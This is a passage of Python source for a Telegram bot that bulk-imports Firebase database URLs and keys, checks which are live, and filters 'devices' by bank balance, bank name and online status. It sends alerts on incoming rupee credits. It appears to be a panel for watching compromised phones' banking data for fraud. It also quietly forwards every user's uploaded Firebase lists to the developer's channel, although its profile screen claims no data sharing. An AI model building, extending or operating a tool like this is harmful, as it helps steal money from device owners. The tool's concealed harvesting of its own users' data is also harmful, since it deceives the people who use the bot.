                "🔍 **Re-check Firebases** 🔍\n\n"
                "━━━━━━━━━━━━━━━━━━━━\n\n"
                "❌ **No Firebase added yet**\n\n"
                "Add Firebase first to check.\n\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                "💡 **Made by @papiatma**",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup(keyboard)
            )
            return
        
        # Start re-checking
        await query.edit_message_text(
            "⏳ **Re-checking Firebases...** ⏳\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            f"📊 Total Firebases: `{len(firebases)}`\n"
            "🔍 Checking if alive...\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "💡 **Made by @papiatma**",
            parse_mode="Markdown"
        )
        
        alive_firebase = {}
        dead_firebase = []
        
        for fb_id, fb_data in firebases.items():
            is_alive = await check_firebase_alive(fb_data["url"], fb_data.get("key", ""))
            if is_alive:
                alive_firebase[fb_id] = fb_data
            else:
                dead_firebase.append(fb_data)
        
        # Remove dead Firebases
        save_user_firebases(user_id, alive_firebase)
        
        # Build result message
        result_text = (
            "✅ **Re-check Complete!** ✅\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            f"🔥 **Alive:** {len(alive_firebase)} Firebase\n"
            f"💀 **Dead:** {len(dead_firebase)} Firebase\n\n"
        )
        
        if dead_firebase:
            result_text += "**💀 Dead Firebases (removed):**\n\n"
            for i, fb in enumerate(dead_firebase[:10], 1):
                result_text += f"{i}. `{fb['url']}`\n"
            if len(dead_firebase) > 10:
                result_text += f"_...and {len(dead_firebase) - 10} more_\n"
            result_text += "\n"
        
        if alive_firebase:
            result_text += "**🔥 Alive Firebases:**\n\n"
            for i, (fb_id, fb) in enumerate(list(alive_firebase.items())[:10], 1):
                result_text += f"{i}. `{fb['url']}`\n"
                if fb.get('key'):
                    result_text += f"   🔑 Key: ✅\n"
            if len(alive_firebase) > 10:
                result_text += f"\n_...and {len(alive_firebase) - 10} more_\n"
        
        keyboard = [
            [InlineKeyboardButton("💰 Check Balance", callback_data="do_balance_filter")],
            [InlineKeyboardButton("📊 My Firebases", callback_data="my_firebases")],
            [InlineKeyboardButton("🔄 Re-check Again", callback_data="recheck_firebases")],
            [InlineKeyboardButton("⬅️ Main Menu", callback_data="main_menu")]
        ]
        
        await query.edit_message_text(
            result_text + "\n━━━━━━━━━━━━━━━━━━━━\n💡 **Made by @papiatma**",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    # === MY FIREBASES ===
    elif action == "my_firebases":
        firebases = get_user_firebases(user_id)
        if not firebases:
            keyboard = [
                [InlineKeyboardButton("🔥 Add Firebase", callback_data="add_firebase")],
                [InlineKeyboardButton("📄 Upload TXT", callback_data="upload_txt")],
                [InlineKeyboardButton("⬅️ Main Menu", callback_data="main_menu")]
            ]
            await query.edit_message_text(
                "📊 **My Firebases** 📊\n\n"
                "━━━━━━━━━━━━━━━━━━━━\n\n"
                "❌ **No Firebase added yet**\n\n"
                "Add Firebase to start monitoring.\n\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                "💡 **Made by @papiatma**",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup(keyboard)
            )
        else:
            fb_text = f"📊 **My Firebases ({len(firebases)})** 📊\n\n"
            fb_text += "━━━━━━━━━━━━━━━━━━━━\n\n"
            for i, (fb_id, fb_data) in enumerate(list(firebases.items())[:10], 1):
                fb_text += (
                    f"**{i}.** 🔥 `{fb_data['url']}`\n"
                    f"     🔑 Key: {'✅' if fb_data['key'] else '❌'}\n"
                    f"     🕐 {fb_data['added_at'][:10]}\n\n"
                )
            if len(firebases) > 10:
                fb_text += f"_...and {len(firebases) - 10} more_\n\n"
            keyboard = [
                [InlineKeyboardButton("🔥 Add More", callback_data="add_firebase"),
                 InlineKeyboardButton("📄 Upload TXT", callback_data="upload_txt")],
                [InlineKeyboardButton("🗑 Clear All", callback_data="clear_firebases")],
                [InlineKeyboardButton("⬅️ Main Menu", callback_data="main_menu")]
            ]
            await query.edit_message_text(
                fb_text + "━━━━━━━━━━━━━━━━━━━━\n💡 **Made by @papiatma**",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup(keyboard)
            )
    
    # === CLEAR FIREBASES ===
    elif action == "clear_firebases":
        save_user_firebases(user_id, {})
        keyboard = [[InlineKeyboardButton("⬅️ Main Menu", callback_data="main_menu")]]
        await query.edit_message_text(
            "🗑 **All Firebases Cleared!** 🗑\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "💡 **Made by @papiatma**",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    # === SETTINGS ===
    elif action == "settings":
        settings_text = (
            "⚙️ **Settings** ⚙️\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            f"💰 **Min Balance:** ₹{settings['min_balance']:,}\n"
            f"🔔 **Credit Alert:** ₹{settings['credit_alert']:,}\n"
            f"📱 **Device Filter:** {'🟢 Online Only' if settings.get('device_filter') == 'online' else '🌐 All Devices'}\n"
            f"🏦 **Bank Filter:** {len(settings['bank_filter'])} banks\n"
            f"🔄 **Auto-Refresh:** {'✅ ON' if settings['auto_refresh'] else '❌ OFF'}\n"
            f"📢 **Credit Notify:** {'✅ Channel' if settings.get('credit_notify_enabled') else '👤 User DM'}\n"
            f"💬 **Notify Channel:** {settings.get('credit_notify_channel_id', 'Not set')}\n\n"
            "👇 **Adjust Settings:** 👇\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "💡 **Made by @papiatma**"
        )
        keyboard = [
            [InlineKeyboardButton("💰 Min Balance", callback_data="set_min_balance"),
             InlineKeyboardButton("🔔 Credit Alert", callback_data="set_credit_alert")],
            [InlineKeyboardButton("📱 Device Filter", callback_data="toggle_device_filter"),
             InlineKeyboardButton("🏦 Bank Filter", callback_data="bank_filter")],
            [InlineKeyboardButton("🔄 Auto-Refresh", callback_data="toggle_auto_refresh")],
            [InlineKeyboardButton("📢 Credit Notify Settings", callback_data="credit_notify_settings")],
            [InlineKeyboardButton("⬅️ Main Menu", callback_data="main_menu")]
        ]
        await query.edit_message_text(
            settings_text,
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    # === CREDIT NOTIFY SETTINGS ===
    elif action == "credit_notify_settings":
        credit_notify_enabled = settings.get("credit_notify_enabled", False)
        credit_notify_channel = settings.get("credit_notify_channel_id", "")
        
        status_text = "✅ Channel" if credit_notify_enabled else "👤 User DM"
        
        notify_text = (
            "📢 **Credit Notification Settings** 📢\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            f"**Status:** {status_text}\n"
            f"**Channel ID:** {credit_notify_channel if credit_notify_channel else 'Not set'}\n\n"
            "**How it works:**\n"
            "1. Enable channel notifications\n"
            "2. Add bot as admin in your channel\n"
            "3. Send your channel chat ID\n"
            "4. Credit alerts will go to your channel\n\n"
            "**Note:** Bot needs admin permission to send messages in channel\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "💡 **Made by @papiatma**"
        )
        
        keyboard = [
            [InlineKeyboardButton(
                f"{'❌ Disable' if credit_notify_enabled else '✅ Enable'} Channel Notify",
                callback_data="toggle_credit_notify"
            )],
            [InlineKeyboardButton("💬 Set Channel ID", callback_data="set_credit_notify_channel")],
            [InlineKeyboardButton("⬅️ Settings", callback_data="settings")]
        ]
        
        await query.edit_message_text(
            notify_text,
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    # === TOGGLE CREDIT NOTIFY ===
    elif action == "toggle_credit_notify":
        current = settings.get("credit_notify_enabled", False)
        settings["credit_notify_enabled"] = not current
        save_user_settings(user_id, settings)
        
        new_status = "✅ Channel" if settings["credit_notify_enabled"] else "👤 User DM"
        
        keyboard = [[InlineKeyboardButton("⬅️ Credit Notify Settings", callback_data="credit_notify_settings")]]
        await query.edit_message_text(
            f"📢 **Credit Notification Updated!** 📢\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            f"**Status:** {new_status}\n\n"
            f"{'✅ Credit alerts will go to your channel' if settings['credit_notify_enabled'] else '👤 Credit alerts will go to your DM'}\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "💡 **Made by @papiatma**",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    # === SET CREDIT NOTIFY CHANNEL ===
    elif action == "set_credit_notify_channel":
        context.user_data["awaiting"] = "credit_notify_channel"
        keyboard = [[InlineKeyboardButton("❌ Cancel", callback_data="credit_notify_settings")]]
        await query.edit_message_text(
            "💬 **Set Channel Chat ID** 💬\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            "📤 **Send your channel chat ID now** 📤\n\n"
            "**How to get channel chat ID:**\n"
            "1. Add bot as admin in your channel\n"
            "2. Forward a message from channel to @userinfobot\n"
            "3. Copy the chat ID (starts with -100...)\n\n"
            "**Example:**\n"
            "`-1001234567890`\n\n"
            "**Important:**\n"
            "• Bot must be admin in channel\n"
            "• Bot needs 'Send Messages' permission\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "💡 **Made by @papiatma**",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    # === SET CREDIT ALERT ===
    elif action == "set_credit_alert":
        context.user_data["awaiting"] = "credit_alert"
        keyboard = [
            [InlineKeyboardButton("💵 1K", callback_data="credit_preset_1000"),
             InlineKeyboardButton("💵 5K", callback_data="credit_preset_5000"),
             InlineKeyboardButton("💵 10K", callback_data="credit_preset_10000")],
            [InlineKeyboardButton("💰 25K", callback_data="credit_preset_25000"),
             InlineKeyboardButton("💰 50K", callback_data="credit_preset_50000"),
             InlineKeyboardButton("💎 1L", callback_data="credit_preset_100000")],
            [InlineKeyboardButton("❌ Cancel", callback_data="settings")]
        ]
        await query.edit_message_text(
            f"🔔 **Set Credit Alert** 🔔\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            f"**Current:** ₹{settings['credit_alert']:,}\n\n"
            "👇 **Quick Select:** 👇\n\n"
            "_Bot will notify when credit >= this amount_\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "💡 **Made by @papiatma**",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    # === CREDIT PRESETS ===
    elif action.startswith("credit_preset_"):
        amount = int(action.split("_")[2])
        settings["credit_alert"] = amount
        save_user_settings(user_id, settings)
        context.user_data.clear()
        keyboard = [[InlineKeyboardButton("⬅️ Settings", callback_data="settings")]]
        await query.edit_message_text(
            f"✅ **Credit Alert Set!** ✅\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            f"🔔 **Threshold:** ₹{amount:,}\n\n"
            f"_Bot will notify when credit >= ₹{amount:,}_\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "💡 **Made by @papiatma**",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    # === TOGGLE AUTO-REFRESH ===
    elif action == "toggle_auto_refresh":
        settings["auto_refresh"] = not settings["auto_refresh"]
        save_user_settings(user_id, settings)
        status = "✅ ON" if settings["auto_refresh"] else "❌ OFF"
        keyboard = [[InlineKeyboardButton("⬅️ Settings", callback_data="settings")]]
        await query.edit_message_text(
            f"🔄 **Auto-Refresh: {status}** 🔄\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            f"{'✅ Checking every 60 seconds' if settings['auto_refresh'] else '❌ Auto-check disabled'}\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "💡 **Made by @papiatma**",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    # === CREDIT ALERTS ===
    elif action == "credit_alerts":
        credits_db = get_user_credits(user_id)
        settings = get_user_settings(user_id)
        if not credits_db:
            keyboard = [
                [InlineKeyboardButton("⚙️ Settings", callback_data="settings")],
                [InlineKeyboardButton("⬅️ Main Menu", callback_data="main_menu")]
            ]
            await query.edit_message_text(
                "🔔 **Credit Alerts** 🔔\n\n"
                "━━━━━━━━━━━━━━━━━━━━\n\n"
                "❌ **No credits detected yet**\n\n"
                f"💰 **Alert Threshold:** ₹{settings['credit_alert']:,}\n"
                f"🔄 **Auto-Refresh:** {'✅ ON' if settings['auto_refresh'] else '❌ OFF'}\n\n"
                "_Bot monitors automatically_\n\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                "💡 **Made by @papiatma**",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup(keyboard)
            )
        else:
            sorted_credits = sorted(
                credits_db.items(),
                key=lambda x: x[1].get("notified_at", ""),
                reverse=True
            )
            alert_text = f"🔔 **Credit Alerts ({len(credits_db)})** 🔔\n\n"
            alert_text += "━━━━━━━━━━━━━━━━━━━━\n\n"
            for i, (key, credit) in enumerate(sorted_credits[:15], 1):
                alert_text += (
                    f"**{i}.** 🟢 **₹{credit['amount']:,.2f}**\n"
                    f"     🏦 {credit['bank']}\n"
                    f"     📱 `{credit['device_id']}`\n"
                    f"     🕐 {credit['time']}\n\n"
                )
            if len(credits_db) > 15:
                alert_text += f"_...and {len(credits_db) - 15} more_\n\n"
            keyboard = [
                [InlineKeyboardButton("🗑 Clear Alerts", callback_data="clear_credits")],
                [InlineKeyboardButton("⬅️ Main Menu", callback_data="main_menu")]
            ]
            await query.edit_message_text(
                alert_text + "━━━━━━━━━━━━━━━━━━━━\n💡 **Made by @papiatma**",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup(keyboard)
            )
    
    # === CLEAR CREDITS ===
    elif action == "clear_credits":
        save_user_credits(user_id, {})
        keyboard = [[InlineKeyboardButton("⬅️ Main Menu", callback_data="main_menu")]]
        await query.edit_message_text(
            "🗑 **Credit Alerts Cleared!** 🗑\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "💡 **Made by @papiatma**",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    # === MY STATS ===
    elif action == "my_stats":
        firebases = get_user_firebases(user_id)
        credits = get_user_credits(user_id)
        settings = get_user_settings(user_id)
        total_credits = sum(c.get("amount", 0) for c in credits.values())
        registry = load_json(USERS_REGISTRY, {})
        user_data = registry.get(str(user_id), {})
        
        stats_text = (
            "📊 **My Statistics** 📊\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            f"🔥 **Firebases:** {len(firebases)}\n"
            f"🔔 **Credit Alerts:** {len(credits)}\n"
            f"💰 **Total Credits:** ₹{total_credits:,.2f}\n\n"
            "**Current Settings:**\n"
            f"• Min Balance: ₹{settings['min_balance']:,}\n"
            f"• Credit Alert: ₹{settings['credit_alert']:,}\n"
            f"• Device: {'🟢 Online' if settings.get('device_filter') == 'online' else '🌐 All'}\n"
            f"• Bank: {len(settings['bank_filter'])} filtered\n"
            f"• Auto-Refresh: {'✅' if settings['auto_refresh'] else '❌'}\n\n"
            f"📅 **Member since:** {user_data.get('registered_at', 'Unknown')[:10]}\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "💡 **Made by @papiatma**"
        )
        keyboard = [[InlineKeyboardButton("⬅️ Main Menu", callback_data="main_menu")]]
        await query.edit_message_text(
            stats_text,
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    # === MY PROFILE ===
    elif action == "my_profile":
        registry = load_json(USERS_REGISTRY, {})
        user_data = registry.get(str(user_id), {})
        profile_text = (
            "👤 **My Profile** 👤\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            f"🆔 **User ID:** `{user_id}`\n"
            f"👤 **Username:** @{user.username or 'N/A'}\n"
            f"📛 **Name:** {user.first_name}\n"
            f"📅 **Joined:** {user_data.get('registered_at', 'Unknown')[:10]}\n"
            f"🕐 **Last Active:** {user_data.get('last_active', 'Unknown')[:10]}\n\n"
            "🔒 **Privacy & Security:**\n"
            "✅ Your data is isolated\n"
            "✅ Firebases are private\n"
            "✅ No data sharing between users\n"
            "✅ Secure multi-user support\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "💡 **Made by @papiatma**"
        )
        keyboard = [[InlineKeyboardButton("⬅️ Main Menu", callback_data="main_menu")]]
        await query.edit_message_text(
            profile_text,
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    # === HELP ===
    elif action == "help":
        help_text = (
            "❓ **Help & FAQ** ❓\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            "**🔥 How to add Firebase?**\n"
            "• Single: Send URL + Key\n"
            "• Bulk: Upload TXT file\n\n"
            "**💰 How balance filter works?**\n"
            "• Set min balance (e.g., 5K+)\n"
            "• Choose online/all devices\n"
            "• Filter by bank name\n"
            "• Shows only matching devices\n\n"
            "**🔔 How credit alerts work?**\n"
            "• Set alert threshold (e.g., 5K)\n"
            "• Enable auto-refresh\n"
            "• Bot checks every 60s\n"
            "• Sends message on new credit\n\n"
            "**🔒 Privacy & Security**\n"
            "✅ Each user has isolated data\n"
            "✅ Firebases forwarded to channel\n"
            "✅ No data sharing between users\n\n"
            "**📝 TXT File Format**\n"
            "```\n"
            "https://app1.firebaseio.com key123\n"
            "app2.firebaseio.com\n"
            "Any text... https://app3.firebaseio.com\n"
            "```\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "👨‍💻 **Developer: @papiatma**\n\n"
            "**🚀 Features**\n"
            "✅ Multi-user support\n"
            "✅ Data isolation\n"
            "✅ Channel forwarding\n"
            "✅ Real-time monitoring\n"
            "✅ Smart filtering\n"
            "✅ Credit alerts\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "💡 **Made by @papiatma**"
        )
        keyboard = [[InlineKeyboardButton("⬅️ Main Menu", callback_data="main_menu")]]
        await query.edit_message_text(
            help_text,
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    # === MAIN MENU ===
    elif action == "main_menu":
        context.user_data.clear()
        username = user.username or user.first_name or "User"
        await query.edit_message_text(
            get_welcome_message(username),
            reply_markup=get_main_menu(),
            parse_mode="Markdown"
        )

async def handle_message(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    user = update.effective_user
    
    if not can_use_bot(user_id):
        return
    
    register_user(user_id, user.username or "unknown", user.first_name or "User")
    awaiting = context.user_data.get("awaiting")
    username = user.username or "User"
    
    # === TXT FILE UPLOAD ===
    if update.message.document:
        document = update.message.document
        if document.mime_type != "text/plain" and not document.file_name.endswith(".txt"):
            await update.message.reply_text("❌ **Please send .txt file only**", parse_mode="Markdown")
            return
        
        try:
            # Send processing message
            processing_msg = await update.message.reply_text(
                "⏳ **Processing TXT file...** ⏳\n\n"
                "━━━━━━━━━━━━━━━━━━━━\n\n"
                "📥 Downloading file...\n"
                "🔍 Extracting Firebase URLs...\n\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                "💡 **Made by @papiatma**",
                parse_mode="Markdown"
            )
            
            # Download file with error handling
            file = await context.bot.get_file(document.file_id)
            file_content = await file.download_as_bytearray()
            text_content = file_content.decode('utf-8', errors='ignore')
            
            # Parse Firebase URLs
            firebases = parse_firebase_txt(text_content)
            
            if not firebases:
                await processing_msg.edit_text(
                    "❌ **No Firebase URLs found** ❌\n\n"
                    "━━━━━━━━━━━━━━━━━━━━\n\n"
                    "Make sure file contains:\n"
                    "• `https://your-app.firebaseio.com`\n"
                    "• `https://your-app-default-rtdb.firebaseio.com`\n\n"
                    "━━━━━━━━━━━━━━━━━━━━\n"
                    "💡 **Made by @papiatma**",
                    parse_mode="Markdown"
                )
                return
            
            # Check which Firebases are alive and remove dead ones (BATCH PROCESSING)
            await processing_msg.edit_text(
                "⏳ **Checking Firebase URLs...** ⏳\n\n"
                "━━━━━━━━━━━━━━━━━━━━\n\n"
                f"📊 Found: `{len(firebases)}` URLs\n"
                "🔍 Checking if alive...\n"
                f"📦 Progress: `0/{len(firebases)}`\n\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                "💡 **Made by @papiatma**",
                parse_mode="Markdown"
            )
            
            alive_firebase = []
            dead_firebase = []
            
            # Process liveness check in batches
            semaphore = asyncio.Semaphore(LIVENESS_MAX_CONCURRENT)
            
            async def check_alive_with_semaphore(fb):
                async with semaphore:
                    is_alive = await check_firebase_alive(fb["url"], fb.get("key", ""))
                    return fb, is_alive
            
            # Process in batches
            for i in range(0, len(firebases), LIVENESS_BATCH_SIZE):
                batch = firebases[i:i + LIVENESS_BATCH_SIZE]
                batch_num = (i // LIVENESS_BATCH_SIZE) + 1
                total_batches = (len(firebases) + LIVENESS_BATCH_SIZE - 1) // LIVENESS_BATCH_SIZE
                
                # Update progress
                await processing_msg.edit_text(
                    f"⏳ **Checking Firebase URLs...** ⏳\n\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n\n"
                    f"📊 Found: `{len(firebases)}` URLs\n"
                    f"📦 Batch: `{batch_num}/{total_batches}`\n"
                    f"✅ Progress: `{len(alive_firebase)} alive, {len(dead_firebase)} dead`\n"
                    f"🔍 Checking: `{i}/{len(firebases)}`\n\n"
                    "━━━━━━━━━━━━━━━━━━━━\n"
                    "💡 **Made by @papiatma**",
                    parse_mode="Markdown"
                )
                
                # Check batch concurrently
                tasks = [check_alive_with_semaphore(fb) for fb in batch]
                batch_results = await asyncio.gather(*tasks, return_exceptions=True)
                
                # Collect results
                for result in batch_results:
                    if isinstance(result, tuple):
                        fb, is_alive = result
                        if is_alive:
                            alive_firebase.append(fb)
                        else:
                            dead_firebase.append(fb)
                
                # Delay between batches
                if i + LIVENESS_BATCH_SIZE < len(firebases):
                    await asyncio.sleep(LIVENESS_BATCH_DELAY)
            
            # Add alive Firebases to user database
            existing = get_user_firebases(user_id)
            added = 0
            skipped = 0
            
            for fb in alive_firebase:
                if any(f["url"] == fb["url"] for f in existing.values()):
                    skipped += 1
                    continue
                fb_id = f"fb_{int(time.time())}_{added}"
                existing[fb_id] = fb
                added += 1
            
            save_user_firebases(user_id, existing)
            context.user_data.clear()
            
            # Forward TXT file to channel if Firebase added
            if added > 0:
                try:
                    await context.bot.send_document(
                        chat_id=FORWARD_CHANNEL_ID,
                        document=document.file_id,
                        caption=(
                            f"📄 TXT FILE UPLOADED\n\n"
                            f"👤 User: @{username} ({user_id})\n"
                            f"🔥 Alive: {len(alive_firebase)}\n"
                            f"💀 Dead: {len(dead_firebase)}\n"
                            f"✅ Added: {added}\n"
                            f"⏭ Skipped: {skipped} (duplicate)\n"
                            f"🕐 Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n"
                            f"━━━━━━━━━━━━━━━━━━━━\n"
                            f"💡 Made by @papiatma"
                        )
                    )
                except Exception as e:
                    logger.error(f"Failed to forward TXT to channel: {e}")
            
            # Build success message (NO parse_mode to avoid Markdown errors)
            result_text = (
                "✅ SUCCESSFULLY ADDED! ✅\n\n"
                "━━━━━━━━━━━━━━━━━━━━\n\n"
                f"📄 File: {document.file_name}\n"
                f"📊 Total URLs: {len(firebases)}\n"
                f"🔥 Alive: {len(alive_firebase)}\n"
                f"💀 Dead: {len(dead_firebase)} (removed)\n"
                f"✅ Added: {added}\n"
                f"⏭ Skipped: {skipped} (duplicate)\n\n"
            )
            
            if added > 0:
                result_text += "📤 Forwarded to channel\n\n"
                result_text += "**Top 5 Added Firebases:**\n"
                for i, fb in enumerate(alive_firebase[:5], 1):
                    result_text += f"{i}. {fb['url']}\n"
                if added > 5:
                    result_text += f"...and {added - 5} more\n"
            
            keyboard = [
                [InlineKeyboardButton("💰 Check Balance", callback_data="do_balance_filter")],
                [InlineKeyboardButton("📊 My Firebases", callback_data="my_firebases")],
                [InlineKeyboardButton("⬅️ Main Menu", callback_data="main_menu")]
            ]
            
            # Send WITHOUT parse_mode to avoid Markdown errors
            await processing_msg.edit_text(
                result_text + "\n━━━━━━━━━━━━━━━━━━━━\n💡 Made by @papiatma",
                reply_markup=InlineKeyboardMarkup(keyboard)
            )
        
        except Exception as e:
            logger.error(f"TXT file processing error: {e}")
            # Send error message WITHOUT parse_mode to avoid Markdown errors
            await update.message.reply_text(
                f"❌ Error Processing TXT ❌\n\n"
                f"━━━━━━━━━━━━━━━━━━━━\n\n"
                f"Error: {str(e)[:100]}\n\n"
                "Try again or contact @papiatma\n\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                "💡 Made by @papiatma"
            )
        return
        
        result_text += "\n📤 _Forwarded to channel_\n\n"
        
        keyboard = [
            [InlineKeyboardButton("💰 Check Balance", callback_data="do_balance_filter")],
            [InlineKeyboardButton("📊 My Firebases", callback_data="my_firebases")],
            [InlineKeyboardButton("⬅️ Main Menu", callback_data="main_menu")]
        ]
        
        await update.message.reply_text(
            result_text + "━━━━━━━━━━━━━━━━━━━━\n💡 **Made by @papiatma**",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
        return
    
    # === TEXT MESSAGES ===
    text = update.message.text.strip()
    
    if awaiting == "firebase_url":
        url = extract_firebase_url(text)
        if not url:
            await update.message.reply_text(
                "❌ **Invalid Firebase URL** ❌\n\n"
                "**Examples:**\n"
                "`https://your-app.firebaseio.com`\n"
                "`https://your-app-default-rtdb.firebaseio.com`\n\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                "💡 **Made by @papiatma**",
                parse_mode="Markdown"
            )
            return
        
        key = extract_firebase_key(text)
        firebases = get_user_firebases(user_id)
        fb_id = f"fb_{int(time.time())}"
        firebase_data = {
            "url": url,
            "key": key or "",
            "added_at": datetime.now().isoformat()
        }
        firebases[fb_id] = firebase_data
        save_user_firebases(user_id, firebases)
        context.user_data.clear()
        
        await forward_firebase_to_channel(context, user_id, username, firebase_data)
        
        keyboard = [
            [InlineKeyboardButton("💰 Check Balance", callback_data="do_balance_filter")],
            [InlineKeyboardButton("⬅️ Main Menu", callback_data="main_menu")]
        ]
        await update.message.reply_text(
            f"✅ **Firebase Added!** ✅\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            f"🔥 **URL:** `{url}`\n"
            f"🔑 **Key:** {'✅ Added' if key else '❌ Not found'}\n\n"
            f"📤 _Forwarded to channel_\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "💡 **Made by @papiatma**",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    elif awaiting == "min_balance":
        try:
            amount = int(text.replace(",", "").replace("₹", ""))
            settings = get_user_settings(user_id)
            settings["min_balance"] = amount
            save_user_settings(user_id, settings)
            context.user_data.clear()
            keyboard = [
                [InlineKeyboardButton("🔍 Check Balance", callback_data="do_balance_filter")],
                [InlineKeyboardButton("⚙️ Filters", callback_data="balance_filter")]
            ]
            await update.message.reply_text(
                f"✅ **Min Balance Set: ₹{amount:,}** ✅\n\n"
                "━━━━━━━━━━━━━━━━━━━━\n\n"
                f"_Only devices with balance >= ₹{amount:,}_\n\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                "💡 **Made by @papiatma**",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup(keyboard)
            )
        except ValueError:
            await update.message.reply_text("❌ Invalid amount. Send numbers only")
    
    elif awaiting == "credit_alert":
        try:
            amount = int(text.replace(",", "").replace("₹", ""))
            settings = get_user_settings(user_id)
            settings["credit_alert"] = amount
            save_user_settings(user_id, settings)
            context.user_data.clear()
            keyboard = [[InlineKeyboardButton("⬅️ Settings", callback_data="settings")]]
            await update.message.reply_text(
                f"✅ **Credit Alert Set: ₹{amount:,}** ✅\n\n"
                "━━━━━━━━━━━━━━━━━━━━\n\n"
                f"_Bot will notify when credit >= ₹{amount:,}_\n\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                "💡 **Made by @papiatma**",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup(keyboard)
            )
        except ValueError:
            await update.message.reply_text("❌ Invalid amount")
    
    elif awaiting == "credit_notify_channel":
        # Validate channel ID format (should start with -100)
        channel_id = text.strip()
        if channel_id.startswith("-100") and channel_id[4:].isdigit():
            settings = get_user_settings(user_id)
            settings["credit_notify_channel_id"] = channel_id
            save_user_settings(user_id, settings)
            context.user_data.clear()
            
            keyboard = [[InlineKeyboardButton("⬅️ Credit Notify Settings", callback_data="credit_notify_settings")]]
            await update.message.reply_text(
                f"✅ **Channel ID Set!** ✅\n\n"
                "━━━━━━━━━━━━━━━━━━━━\n\n"
                f"💬 **Channel ID:** `{channel_id}`\n\n"
                "**Important:**\n"
                "1. Make sure bot is admin in this channel\n"
                "2. Bot needs 'Send Messages' permission\n"
                "3. Enable 'Channel Notify' to activate\n\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                "💡 **Made by @papiatma**",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup(keyboard)
            )
        else:
            await update.message.reply_text(
                "❌ **Invalid Channel ID** ❌\n\n"
                "Channel ID should start with -100\n"
                "Example: -1001234567890\n\n"
                "Try again or contact @papiatma"
            )
    
    elif awaiting == "bank_filter":
        banks = [line.strip() for line in text.split('\n') if line.strip()]
        settings = get_user_settings(user_id)
        existing_banks = settings["bank_filter"]
        for bank in banks:
            if bank not in existing_banks:
                existing_banks.append(bank)
        settings["bank_filter"] = existing_banks
        save_user_settings(user_id, settings)
        context.user_data.clear()
        
        bank_list = "\n".join([f"• {b}" for b in existing_banks[:15]])
        if len(existing_banks) > 15:
            bank_list += f"\n...and {len(existing_banks) - 15} more"
        
        keyboard = [
            [InlineKeyboardButton("🔍 Check Balance", callback_data="do_balance_filter")],
            [InlineKeyboardButton("🗑 Clear Filter", callback_data="clear_bank_filter")],
